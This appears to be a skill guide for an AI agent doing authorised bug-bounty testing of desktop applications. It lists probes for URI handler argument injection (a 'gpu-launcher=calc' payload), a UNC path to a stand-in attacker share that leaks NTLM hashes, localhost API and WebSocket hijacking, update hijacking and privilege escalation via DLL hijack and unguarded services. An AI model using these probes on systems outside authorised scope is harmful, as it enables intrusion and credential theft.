---
name: desktop_applications
description: Native desktop clients and agents (Windows/macOS/Linux) in bug-bounty scope — custom URI handlers, local HTTP/WebSocket/IPC servers, auto-updaters, installers and services running elevated, DLL/dylib hijacking, stored secrets — remote and local attack paths
---

# Desktop Applications and Local Agents

Desktop programs (VPN clients, password managers, chat apps, sync clients,
security agents, game launchers, dev tools) pay most for **remote** paths: a web
page or link that makes the installed app do something. Local privilege
escalation through the app's elevated service is the second big class. Electron
apps have their own skill (`technologies/electron_desktop_apps`).

## Where this runs

The sandbox is Linux with no GUI desktop: it can unpack and statically analyse
Windows/macOS/Linux builds (`7z x` installers and MSIs, `jadx`, `radare2`,
`strings`, Electron ASAR extraction in `technologies/electron_desktop_apps`),
and run Linux builds headless. Dynamic tests of Windows/macOS clients (URI
handlers, local servers, elevated services) need a VM the operator provides:
write the exact PoC (link, HTML page, file) and ask with `wait_for_user`, or
report the path with file:line evidence and mark it untested dynamically.
Linux clients: run them in the sandbox and test local servers with `ss -lntp`
plus `curl`/`websockets` from a page served on `127.0.0.1:8088`.

## Recon

| Item | How |
|---|---|
| What runs | process list, services/daemons/launch agents installed with the app, listening ports (`netstat -ano` / `lsof -iTCP -sTCP:LISTEN`) |
| URI schemes | Windows `HKCR\<scheme>\shell\open\command`; macOS `Info.plist` `CFBundleURLTypes`; Linux `.desktop` `MimeType=x-scheme-handler/...` |
| Framework | .NET (dnSpy/ILSpy decompile), Java (jadx), Electron (`app.asar`), Qt/C++ (Ghidra), Go/Rust (Ghidra + symbols) — see `exploitation/reverse_engineering` |
| Update mechanism | update URLs, signature checks, where downloads land, who runs the installer |
| Stored data | `%APPDATA%`, `~/Library/Application Support`, `~/.config` — tokens, DBs, logs |

## Remote attack paths — probe and signal

| Path | Probe | Signal |
|---|---|---|
| URI handler argument injection | `app://open?file=..`, `app://--flag=value`, spaces/quotes breaking into extra command-line args (`app:// --gpu-launcher="calc"` style for Chromium-based) | app executes arguments, opens local files, loads remote content, or performs actions without confirmation |
| URI handler → path/UNC | `app://open?path=\\attacker\share\x` | NTLM hash leak (Windows) or remote file execution |
| Local HTTP server (`127.0.0.1:<port>`) | from a web page: `fetch('http://127.0.0.1:PORT/api/...')`; check CORS (`Access-Control-Allow-Origin: *` / reflected), Host header validation, auth tokens | any website can call the local API → data theft or actions; DNS rebinding if Host isn't checked (`dns_rebinding`) |
| Local WebSocket server | `new WebSocket('ws://127.0.0.1:PORT')` from your origin | no Origin check → CSWSH (`protocols/websocket`) |
| Auto-update | MitM-able HTTP update URL, unsigned packages, signature check before vs after download (TOCTOU), downgrade to vulnerable signed version | remote code execution via update (prove with your own server in a lab setup) |
| Embedded browser views | loading remote content with privileged bridges | XSS → native bridge = RCE |
| File format parsing | project/config files that execute macros, scripts or load plugins on open | "open this file" RCE (one-click; check program's stance on social-engineering requirement) |

## Local attack paths (elevated components)

| Path | Signal |
|---|---|
| Service running as SYSTEM/root exposing named pipe / local socket / RPC without caller checks | unprivileged user triggers privileged action (file write, install, command) |
| Writable install dir or DLL search path of the elevated service (`C:\ProgramData\Vendor\` with user write) | DLL hijack → SYSTEM |
| Installer/repair (MSI) running as SYSTEM using user-writable temp files | file-swap race (symlink/junction via oplocks) |
| macOS privileged helper (`SMJobBless`, XPC) without client code-signing validation | any process calls the helper |
| Linux setuid helpers, polkit rules shipped by the app | `host/linux_privilege_escalation` |
| Secrets stored in plaintext readable by other users | low unless multi-user is the threat model |

See `host/windows_privilege_escalation` for proof boundaries.

## Proof standard

- App name, version, OS; the link/page/file that triggers the bug, and the effect (calculator spawn for RCE is the accepted marker; a file written to a temp path; data read via local API). For local EoP: `whoami` output as the elevated user via the app's component.

## Anti-patterns

- Attacks requiring an already-compromised local admin.
- DLL hijacking from user-writable dirs that only affects the user's own process (no privilege boundary).
- "Token stored in plaintext in my profile" with no cross-user or remote angle.
